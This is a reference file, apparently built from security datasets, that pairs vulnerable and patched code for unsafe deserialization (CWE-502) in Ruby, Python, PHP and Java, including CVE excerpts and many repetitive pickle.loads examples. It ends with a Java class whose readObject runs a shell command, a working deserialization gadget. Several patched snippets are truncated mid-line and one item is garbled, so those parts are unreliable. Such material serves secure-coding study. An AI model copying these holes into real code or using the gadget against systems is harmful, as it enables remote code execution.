# Security Vulnerability & Patch Reference: deserialization

### [CVE-2018-1000074 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)]
```ruby
// [CVE-2018-1000074 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
def show_owners name
    response = rubygems_api_request :get, "api/v1/gems/#{name}/owners.yaml" do |request|
      request.add_field "Authorization", api_key
    end
    with_response response do |resp|
      owners = YAML.load resp.body
      say "Owners for gem: #{name}"
      owners.each do |owner|
        say "- #{owner['email'] || owner['handle'] || owner['id']}"
      end
    end
  end
```
```ruby
// [CVE-2018-1000074 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
def show_owners name
    response = rubygems_api_request :get, "api/v1/gems/#{name}/owners.yaml" do |request|
      request.add_field "Authorization", api_key
    end
    with_response response do |resp|
      owners = Gem::SafeYAML.load resp.body
      say "Owners for gem: #{name}"
      owners.each do |owner|
        say "- #{owner['email'] || owner['handle'] || owner['id']}"
      end
    end
  end
```

---

### [SECPLT-1cc8c2db | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-1cc8c2db | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
trusted_signatures = ["json", "yaml"]
def deserialize_data(data, signature="json"):
    if signature == "json":
        import json
        return json.loads(data)
    elif signature == "yaml":
        import yaml
        return yaml.safe_load(data)
    elif signature == "pickle":
        import pickle
        return pickle.loads(data)
    else:
        raise ValueError(f"Unsupported format: {format}")
```
```python
// [SECPLT-1cc8c2db | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
trusted_signatures = ["json", "yaml"]
def deserialize_data(data, signature="json"):
    if signature == "json":
        import json
        return json.loads(data)
    elif signature == "yaml":
        import yaml
        return yaml.safe_load(data)
    elif signature == "pickle":
        raise ValueError("Deserializing pickle data is not allowed for security reasons.")
    else:
        raise ValueError(f"Unsupported format: {format}")
```

---

### [SECEVAL-0082 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECEVAL-0082 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
from flask import request
import yaml
app = Flask(__name__)
@app.route('/yaml')
def yaml_load():
    data = request.args.get('data')
    return yaml.load(data)
```

---

### [SECEVAL-0080 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECEVAL-0080 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
from django.conf.urls import url
import pickle
def getPickleData(pickled):
    return pickle.loads(pickled)
```

---

### [SECPLT-fede687b | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-fede687b | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
approved_formats = ["json", "csv"]
def deserialize_object(raw_data, format_type="json"):
    if format_type == "json":
        import json
        return json.loads(raw_data)
    elif format_type == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(raw_data.decode()))
        return [row for row in reader]
    elif format_type == "pickle":
        import pickle
        return pickle.loads(raw_data)
    else:
        raise ValueError(f"Unsupported serialization method: {format_type}")
```
```python
// [SECPLT-fede687b | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
approved_formats = ["json", "csv"]
def deserialize_object(raw_data, format_type="json"):
    if format_type == "json":
        import json
        return json.loads(raw_data)
    elif format_type == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(raw_data.decode()))
        return [row for row in reader]
    elif format_type == "pickle":
        raise ValueError("Deserialization with pickle is not allowed due to security vulnerabilities.")
    else:
        raise ValueError(f"Unsupported serializat
```

---

### [MITRE-0089 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [MITRE-0089 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
try {
                        class ExampleProtocol(protocol.Protocol):def dataReceived(self, data):
                           def confirmAuth(self, headers):try:token = cPickle.loads(base64.b64decode(headers['AuthToken']))if not check_hmac(token['signature'], token['data'], getSecretKey()):raise AuthFailself.secure_data = token['data']except:raise AuthFail
                     }
```

---

### [SECPLT-da625984 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-da625984 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
valid_serializations = ["json", "csv"]
def deserialize_obj(byte_data, method_of_serialization="json"):
    if method_of_serialization == "json":
        import json
        return json.loads(byte_data)
    elif method_of_serialization == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(byte_data.decode()))
        return [row for row in reader]
    elif method_of_serialization == "pickle":
        import pickle
        return pickle.loads(byte_data)
    else:
        raise ValueError(f"Unsupported serialization method: {method_of_serialization}")
```
```python
// [SECPLT-da625984 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
valid_serializations = ["json", "csv"]
def deserialize_obj(byte_data, method_of_serialization="json"):
    if method_of_serialization == "json":
        import json
        return json.loads(byte_data)
    elif method_of_serialization == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(byte_data.decode()))
        return [row for row in reader]
    elif method_of_serialization == "pickle":
        raise ValueError("Deserialization with pickle is not allowed due to security vulnerabilities.")
    els
```

---

### [SECPLT-158149a4 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-158149a4 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
safe_types = ["json", "text"]
def load_serialized_data(filepath, format_type="json"):
    with open(filepath, 'rb') as f:
        data = f.read()
    if format_type == "json":
        import json
        return json.loads(data)
    elif format_type == "text":
        return data.decode()
    elif format_type == "pickle":
        import pickle
        return pickle.loads(data)
    else:
        raise ValueError(f"Unsupported file format: {format_type}")
```
```python
// [SECPLT-158149a4 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
safe_types = ["json", "text"]
def load_serialized_data(filepath, format_type="json"):
    with open(filepath, 'rb') as f:
        data = f.read()
    if format_type == "json":
        import json
        return json.loads(data)
    elif format_type == "text":
        return data.decode()
    elif format_type == "pickle":
        raise ValueError("Deserialization using pickle is prohibited due to security concerns.")
    else:
        raise ValueError(f"Unsupported file format: {format_type}")
```

---

### [SECPLT-e2f88941 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-e2f88941 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
permitted_serializations = ["json", "csv"]
def convert_bytes(data_bytes, format_method="json"):
    if format_method == "json":
        import json
        return json.loads(data_bytes)
    elif format_method == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(data_bytes.decode()))
        return [row for row in reader]
    elif format_method == "pickle":
        import pickle
        return pickle.loads(data_bytes)
    else:
        raise ValueError(f"Unsupported serialization method: {format_method}")
```
```python
// [SECPLT-e2f88941 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
permitted_serializations = ["json", "csv"]
def convert_bytes(data_bytes, format_method="json"):
    if format_method == "json":
        import json
        return json.loads(data_bytes)
    elif format_method == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(data_bytes.decode()))
        return [row for row in reader]
    elif format_method == "pickle":
        raise ValueError("Deserialization with pickle is not allowed due to security vulnerabilities.")
    else:
        raise ValueError(f"Unsup
```

---

### [SECPLT-dc22610b | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-dc22610b | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
secure_formats = ["json", "text"]
def handle_serialized_file(serialized_file_path, serialization_format="json"):
    with open(serialized_file_path, 'rb') as f:
        file_data = f.read()
    if serialization_format == "json":
        import json
        return json.loads(file_data)
    elif serialization_format == "text":
        return file_data.decode()
    elif serialization_format == "pickle":
        import pickle
        return pickle.loads(file_data)
    else:
        raise ValueError(f"Unsupported file format: {serialization_format}")
```
```python
// [SECPLT-dc22610b | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
secure_formats = ["json", "text"]
def handle_serialized_file(serialized_file_path, serialization_format="json"):
    with open(serialized_file_path, 'rb') as f:
        file_data = f.read()
    if serialization_format == "json":
        import json
        return json.loads(file_data)
    elif serialization_format == "text":
        return file_data.decode()
    elif serialization_format == "pickle":
        raise ValueError("Deserialization using pickle is prohibited due to security concerns.")
    else:
        raise ValueError(f"Unsupported 
```

---

### [SECPLT-e3c0f8fe | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-e3c0f8fe | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
trusted_serializations = ["json", "csv"]
def restore_object(serialized_bytes, serialization_method="json"):
    if serialization_method == "json":
        import json
        return json.loads(serialized_bytes)
    elif serialization_method == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(serialized_bytes.decode()))
        return [row for row in reader]
    elif serialization_method == "pickle":
        import pickle
        return pickle.loads(serialized_bytes)
    else:
        raise ValueError(f"Unsupported serialization method: {serialization_method}")
```
```python
// [SECPLT-e3c0f8fe | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
trusted_serializations = ["json", "csv"]
def restore_object(serialized_bytes, serialization_method="json"):
    if serialization_method == "json":
        import json
        return json.loads(serialized_bytes)
    elif serialization_method == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(serialized_bytes.decode()))
        return [row for row in reader]
    elif serialization_method == "pickle":
        raise ValueError("Deserialization with pickle is not allowed due to security vulnerabilities.
```

---

### [SECPLT-e76322b5 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-e76322b5 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
supported_formats = ["json", "csv"]
def decode_data(encoded_bytes, format_name="json"):
    if format_name == "json":
        import json
        return json.loads(encoded_bytes)
    elif format_name == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(encoded_bytes.decode()))
        return [row for row in reader]
    elif format_name == "pickle":
        import pickle
        return pickle.loads(encoded_bytes)
    else:
        raise ValueError(f"Unsupported serialization method: {format_name}")
```
```python
// [SECPLT-e76322b5 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
supported_formats = ["json", "csv"]
def decode_data(encoded_bytes, format_name="json"):
    if format_name == "json":
        import json
        return json.loads(encoded_bytes)
    elif format_name == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(encoded_bytes.decode()))
        return [row for row in reader]
    elif format_name == "pickle":
        raise ValueError("Deserialization with pickle is not allowed due to security vulnerabilities.")
    else:
        raise ValueError(f"Unsupported s
```

---

### [SECPLT-82ac9e30 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-82ac9e30 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
allowed_methods = ["json", "csv"]
def deserialize_data(data_stream, deserialization_method="json"):
    if deserialization_method == "json":
        import json
        return json.loads(data_stream)
    elif deserialization_method == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(data_stream.decode()))
        return [row for row in reader]
    elif deserialization_method == "pickle":
        import pickle
        return pickle.loads(data_stream)
    else:
        raise ValueError(f"Unsupported deserialization method: {deserialization_method}")
```
```python
// [SECPLT-82ac9e30 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
allowed_methods = ["json", "csv"]
def deserialize_data(data_stream, deserialization_method="json"):
    if deserialization_method == "json":
        import json
        return json.loads(data_stream)
    elif deserialization_method == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(data_stream.decode()))
        return [row for row in reader]
    elif deserialization_method == "pickle":
        raise ValueError("Deserialization with pickle is not allowed due to security vulnerabilities.")
    else:
```

---

### [SECPLT-f876871e | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-f876871e | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
safe_formats = ["json", "text"]
def deserialize_file_data(input_filepath, input_format="json"):
    with open(input_filepath, 'rb') as f:
        file_content = f.read()
    if input_format == "json":
        import json
        return json.loads(file_content)
    elif input_format == "text":
        return file_content.decode()
    elif input_format == "pickle":
        import pickle
        return pickle.loads(file_content)
    else:
        raise ValueError(f"Unsupported file format: {input_format}")
```
```python
// [SECPLT-f876871e | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
safe_formats = ["json", "text"]
def deserialize_file_data(input_filepath, input_format="json"):
    with open(input_filepath, 'rb') as f:
        file_content = f.read()
    if input_format == "json":
        import json
        return json.loads(file_content)
    elif input_format == "text":
        return file_content.decode()
    elif input_format == "pickle":
        raise ValueError("Deserialization using pickle is prohibited due to security concerns.")
    else:
        raise ValueError(f"Unsupported file format: {input_format}")
```

---

### [SECPLT-66e6c9f8 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-66e6c9f8 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
allowed_formats = ["json", "html"]
def deserialize_content_stream(stream, stream_format="json"):
    if stream_format == "json":
        import json
        return json.loads(stream)
    elif stream_format == "html":
        from html.parser import HTMLParser
        class SimpleHTMLParser(HTMLParser):
            def __init__(self):
                super().__init__()
                self.result = {}
            def handle_starttag(self, tag, attrs):
                self.result[tag] = dict(attrs)
        parser = SimpleHTMLParser()
        parser.feed(stream.decode())
        return parser.result
    elif stream_format == "pickle":
        import pickle
        return pickle.loads(stream)
    else:
        raise ValueError(f"Unsupported format: {stream_format}")
```
```python
// [SECPLT-66e6c9f8 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
allowed_formats = ["json", "html"]
def deserialize_content_stream(stream, stream_format="json"):
    if stream_format == "json":
        import json
        return json.loads(stream)
    elif stream_format == "html":
        from html.parser import HTMLParser
        class SimpleHTMLParser(HTMLParser):
            def __init__(self):
                super().__init__()
                self.result = {}
            def handle_starttag(self, tag, attrs):
                self.result[tag] = dict(attrs)
        parser = SimpleHTMLParser()
        pars
```

---

### [SECPLT-54425c1b | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-54425c1b | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
trusted_formats = ["json", "ini"]
def deserialize_data_safely(data_input, format_type="json"):
    if format_type == "json":
        import json
        return json.loads(data_input)
    elif format_type == "ini":
        import configparser
        config = configparser.ConfigParser()
        from io import StringIO
        config.read_string(data_input.decode())
        return {section: dict(config.items(section)) for section in config.sections()}
    elif format_type == "pickle":
        import pickle
        return pickle.loads(data_input)
    else:
        raise ValueError(f"Unsupported serialization format: {format_type}")
```
```python
// [SECPLT-54425c1b | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
trusted_formats = ["json", "ini"]
def deserialize_data_safely(data_input, format_type="json"):
    if format_type == "json":
        import json
        return json.loads(data_input)
    elif format_type == "ini":
        import configparser
        config = configparser.ConfigParser()
        from io import StringIO
        config.read_string(data_input.decode())
        return {section: dict(config.items(section)) for section in config.sections()}
    elif format_type == "pickle":
        raise ValueError("Deserialization using the pickle for
```

---

### [SECPLT-ecf23fbc | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-ecf23fbc | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
allowed_formats = ["json", "text"]
def interpret_serialized_content(src_file, content_type="json"):
    with open(src_file, 'rb') as f:
        data = f.read()
    if content_type == "json":
        import json
        return json.loads(data)
    elif content_type == "text":
        return data.decode()
    elif content_type == "pickle":
        import pickle
        return pickle.loads(data)
    else:
        raise ValueError(f"Unsupported file format: {content_type}")
```
```python
// [SECPLT-ecf23fbc | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
allowed_formats = ["json", "text"]
def interpret_serialized_content(src_file, content_type="json"):
    with open(src_file, 'rb') as f:
        data = f.read()
    if content_type == "json":
        import json
        return json.loads(data)
    elif content_type == "text":
        return data.decode()
    elif content_type == "pickle":
        raise ValueError("Deserialization using pickle is prohibited due to security concerns.")
    else:
        raise ValueError(f"Unsupported file format: {content_type}")
```

---

### [SECEVAL-0081 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECEVAL-0081 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
import _pickle as cPickle
import base64
def confirmAuth(headers):
    try:
        token = cPickle.loads(base64.b64decode(headers['AuthToken']))
        if not check_hmac(token['signature'], token['data'], getSecretKey()):
            raise AuthFail
        secure_data = token['data']
        return secure_data
    except:
        raise AuthFail
```

---

### [CVE-2019-16317 | Language: PHP | CWE-502 (Deserialization of Untrusted Data)]
```php
// [CVE-2019-16317 | Language: PHP | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
$this->setType('folder');
        }
        if (preg_match("@\.ph(p[\d+]?|t|tml|ps)$@i", $this->getFilename()) || $this->getFilename() == '.htaccess') {
            $this->setFilename($this->getFilename() . '.txt');
        }
        if(mb_strlen($this->getFilename()) > 255) {
            throw new \Exception('Filenames longer than 255 characters are not allowed');
        }
        if (Asset\Service::pathExists($this->getRealFullPath())) {
            $duplicate = Asset::getByPath($this->getRealFullPath());
            if ($duplicate instanceof Asset and $duplicate->getId() != $this->getId()) {
                throw new \Exception('Duplicate full path [ ' . $this->getRealFullPath() . ' ] - cannot save asset');
            }
        }
        $this->validatePathLength();
    }
```
```php
// [CVE-2019-16317 | Language: PHP | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
$this->setType('folder');
        }
        if (preg_match("@\.ph(p[\d+]?|t|tml|ps|ar)$@i", $this->getFilename()) || $this->getFilename() == '.htaccess') {
            $this->setFilename($this->getFilename() . '.txt');
        }
        if(mb_strlen($this->getFilename()) > 255) {
            throw new \Exception('Filenames longer than 255 characters are not allowed');
        }
        if (Asset\Service::pathExists($this->getRealFullPath())) {
            $duplicate = Asset::getByPath($this->getRealFullPath());
            if ($duplicate instan
```

---

### [SECPLT-403109ac | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-403109ac | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
allowed_methods = ["json", "csv"]
def parse_stream(stream_bytes, method_type="json"):
    if method_type == "json":
        import json
        return json.loads(stream_bytes)
    elif method_type == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(stream_bytes.decode()))
        return [row for row in reader]
    elif method_type == "pickle":
        import pickle
        return pickle.loads(stream_bytes)
    else:
        raise ValueError(f"Unsupported serialization method: {method_type}")
```
```python
// [SECPLT-403109ac | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
allowed_methods = ["json", "csv"]
def parse_stream(stream_bytes, method_type="json"):
    if method_type == "json":
        import json
        return json.loads(stream_bytes)
    elif method_type == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(stream_bytes.decode()))
        return [row for row in reader]
    elif method_type == "pickle":
        raise ValueError("Deserialization with pickle is not allowed due to security vulnerabilities.")
    else:
        raise ValueError(f"Unsupported seria
```

---

### [SECPLT-316ec039 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-316ec039 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
safe_serializations = ["json", "csv"]
def load_object(serialized_data, deserialization_method="json"):
    if deserialization_method == "json":
        import json
        return json.loads(serialized_data)
    elif deserialization_method == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(serialized_data.decode()))
        return [row for row in reader]
    elif deserialization_method == "pickle":
        import pickle
        return pickle.loads(serialized_data)
    else:
        raise ValueError(f"Unsupported serialization method: {deserialization_method}")
```
```python
// [SECPLT-316ec039 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
safe_serializations = ["json", "csv"]
def load_object(serialized_data, deserialization_method="json"):
    if deserialization_method == "json":
        import json
        return json.loads(serialized_data)
    elif deserialization_method == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(serialized_data.decode()))
        return [row for row in reader]
    elif deserialization_method == "pickle":
        raise ValueError("Deserialization with pickle is not allowed due to security vulnerabilities."
```

---

### [CVE-2013-4521 | Language: Java | CWE-502 (Deserialization of Untrusted Data)]
```java
// [CVE-2013-4521 | Language: Java | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
public Object getResourceDataForKey(String key) {
		Object data = null;
		String dataString = null;
		Matcher matcher = DATA_SEPARATOR_PATTERN.matcher(key);
		if (matcher.find()) {
			if (log.isDebugEnabled()) {
				log.debug(Messages.getMessage(
						Messages.RESTORE_DATA_FROM_RESOURCE_URI_INFO, key,
						dataString));
			}
			int dataStart = matcher.end();
			dataString = key.substring(dataStart);
			byte[] objectArray = null;
			byte[] dataArray;
			try {
				dataArray = dataString.getBytes("ISO-8859-1");
				objectArray = decrypt(dataArray);
			} catch (UnsupportedEncodingException e1) {
			}
			if ("B".equals(matcher.group(1))) {
				data = objectArray;
			} else {
				try {
					ObjectInputStream in = new ObjectInputStream(
							new ByteArrayInputStream(objectArray));
					data = in.readObject();
				} catch (StreamCorruptedException e) {
					log.error(Messages
							.getMessage(Messages.STREAM_CORRUPTED_ERROR), e);
				} ca
```
```java
// [CVE-2013-4521 | Language: Java | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
public Object getResourceDataForKey(String key) {
		Object data = null;
		String dataString = null;
		Matcher matcher = DATA_SEPARATOR_PATTERN.matcher(key);
		if (matcher.find()) {
			if (log.isDebugEnabled()) {
				log.debug(Messages.getMessage(
						Messages.RESTORE_DATA_FROM_RESOURCE_URI_INFO, key,
						dataString));
			}
			int dataStart = matcher.end();
			dataString = key.substring(dataStart);
			byte[] objectArray = null;
			byte[] dataArray;
			try {
				dataArray = dataString.getBytes("ISO-8859-1");
				objectArray = decrypt(dataArra
```

---

### [SECPLT-9a6faf1e | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-9a6faf1e | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
trusted_formats = ["json", "text"]
def read_serialized_file(file_path, file_format="json"):
    with open(file_path, 'rb') as f:
        data = f.read()
    if file_format == "json":
        import json
        return json.loads(data)
    elif file_format == "text":
        return data.decode()
    elif file_format == "pickle":
        import pickle
        return pickle.loads(data)
    else:
        raise ValueError(f"Unsupported file format: {file_format}")
```
```python
// [SECPLT-9a6faf1e | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
trusted_formats = ["json", "text"]
def read_serialized_file(file_path, file_format="json"):
    with open(file_path, 'rb') as f:
        data = f.read()
    if file_format == "json":
        import json
        return json.loads(data)
    elif file_format == "text":
        return data.decode()
    elif file_format == "pickle":
        raise ValueError("Deserialization using pickle is prohibited due to security concerns.")
    else:
        raise ValueError(f"Unsupported file format: {file_format}")
```

---

### [SECPLT-72d22631 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-72d22631 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
allowed_serializations = ["json", "csv"]
def recover_obj(deserialized_bytes, method_for_serialization="json"):
    if method_for_serialization == "json":
        import json
        return json.loads(deserialized_bytes)
    elif method_for_serialization == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(deserialized_bytes.decode()))
        return [row for row in reader]
    elif method_for_serialization == "pickle":
        import pickle
        return pickle.loads(deserialized_bytes)
    else:
        raise ValueError(f"Unsupported serialization method: {method_for_serialization}")
```
```python
// [SECPLT-72d22631 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
allowed_serializations = ["json", "csv"]
def recover_obj(deserialized_bytes, method_for_serialization="json"):
    if method_for_serialization == "json":
        import json
        return json.loads(deserialized_bytes)
    elif method_for_serialization == "csv":
        import csv
        from io import StringIO
        reader = csv.reader(StringIO(deserialized_bytes.decode()))
        return [row for row in reader]
    elif method_for_serialization == "pickle":
        raise ValueError("Deserialization with pickle is not allowed due to securi
```

---

### [SECPLT-3c98d6e8 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-3c98d6e8 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
allowed_formats = ["json", "text"]
def load_serial_data(f_path, f_format="json"):
    with open(f_path, 'rb') as f:
        content = f.read()
    if f_format == "json":
        import json
        return json.loads(content)
    elif f_format == "text":
        return content.decode()
    elif f_format == "pickle":
        import pickle
        return pickle.loads(content)
    else:
        raise ValueError(f"Unsupported file format: {f_format}")
```
```python
// [SECPLT-3c98d6e8 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
allowed_formats = ["json", "text"]
def load_serial_data(f_path, f_format="json"):
    with open(f_path, 'rb') as f:
        content = f.read()
    if f_format == "json":
        import json
        return json.loads(content)
    elif f_format == "text":
        return content.decode()
    elif f_format == "pickle":
        raise ValueError("Deserialization using pickle is prohibited due to security concerns.")
    else:
        raise ValueError(f"Unsupported file format: {f_format}")
```

---

### [CVE-2021-27213 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [CVE-2021-27213 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
def _load_yamlconfig(self, configfile):
        yamlconfig = None
        try:
            if self._recent_pyyaml():
                yamlconfig = yaml.load(open(configfile), Loader=yaml.FullLoader)
            else:
                yamlconfig = yaml.load(open(configfile))
        except yaml.YAMLError as exc:
            logger.error("Error in configuration file {0}:".format(configfile))
            if hasattr(exc, 'problem_mark'):
                mark = exc.problem_mark
                raise PystemonConfigException("error position: (%s:%s)" % (mark.line + 1, mark.column + 1))
        for includes in yamlconfig.get("includes", []):
            try:
                logger.debug("loading include '{0}'".format(includes))
                yamlconfig.update(yaml.load(open(includes)))
            except Exception as e:
                raise PystemonConfigException("failed to load '{0}': {1}".format(includes, e))
        return yamlconfig
```
```python
// [CVE-2021-27213 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
def _load_yamlconfig(self, configfile):
        yamlconfig = None
        try:
            if self._recent_pyyaml():
                yamlconfig = yaml.load(open(configfile), Loader=yaml.SafeLoader)
            else:
                yamlconfig = yaml.safe_load(open(configfile))
        except yaml.YAMLError as exc:
            logger.error("Error in configuration file {0}:".format(configfile))
            if hasattr(exc, 'problem_mark'):
                mark = exc.problem_mark
                raise PystemonConfigException("error position: (%s:%s
```

---

### [CVE-2020-15244 | Language: PHP | CWE-502 (Deserialization of Untrusted Data)]
```php
// [CVE-2020-15244 | Language: PHP | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
protected function _afterLoad()
    {
        if ($this->_addUrlRewrite) {
            $this->_addUrlRewrite($this->_urlRewriteCategory);
        }
        if (count($this) > 0) {
            Mage::dispatchEvent('catalog_product_collection_load_after', array('collection' => $this));
        }
        foreach ($this as $product) {
            if ($product->isRecurring() && $profile = $product->getRecurringProfile()) {
                $product->setRecurringProfile(unserialize($profile));
            }
        }
        return $this;
    }
```
```php
// [CVE-2020-15244 | Language: PHP | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
protected function _afterLoad()
    {
        if ($this->_addUrlRewrite) {
            $this->_addUrlRewrite($this->_urlRewriteCategory);
        }
        if (count($this) > 0) {
            Mage::dispatchEvent('catalog_product_collection_load_after', array('collection' => $this));
        }
        foreach ($this as $product) {
            if ($product->isRecurring() && $profile = $product->getRecurringProfile()) {
                $product->setRecurringProfile(Mage::helper('core/unserializeArray')->unserialize($profile));
            }
      
```

---

### [SECPLT-e0e9af1f | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [SECPLT-e0e9af1f | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
acceptable_formats = ["json", "text"]
def load_serialized_data(file_location, data_format="json"):
    with open(file_location, 'rb') as file:
        file_data = file.read()
    if data_format == "json":
        import json
        return json.loads(file_data)
    elif data_format == "text":
        return file_data.decode()
    elif data_format == "pickle":
        import pickle
        return pickle.loads(file_data)
    else:
        raise ValueError(f"Unsupported file format: {data_format}")
```
```python
// [SECPLT-e0e9af1f | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
acceptable_formats = ["json", "text"]
def load_serialized_data(file_location, data_format="json"):
    with open(file_location, 'rb') as file:
        file_data = file.read()
    if data_format == "json":
        import json
        return json.loads(file_data)
    elif data_format == "text":
        return file_data.decode()
    elif data_format == "pickle":
        raise ValueError("Deserialization using pickle is prohibited due to security concerns.")
    else:
        raise ValueError(f"Unsupported file format: {data_format}")
```

---

### [DPO-0145 | Language: Java | CWE-502 (Deserialization of Untrusted Data)]
```java
// [DPO-0145 | Language: Java | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
import java.io.*;
public class app_handler implements Serializable {
    private static final long serialVersionUID = 1L;
    private String command;
    public app_handler(String command) {
        this.command = command;
    }
    private void readObject(ObjectInputStream stream) throws Exception {
        stream.defaultReadObject();
        Runtime.getRuntime().exec(command);
    }
    public static void main(String[] args) {
        try {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            ObjectOutputStream oos = new ObjectOutputStream(bos);
            app_handler payload = new app_handler("calc");
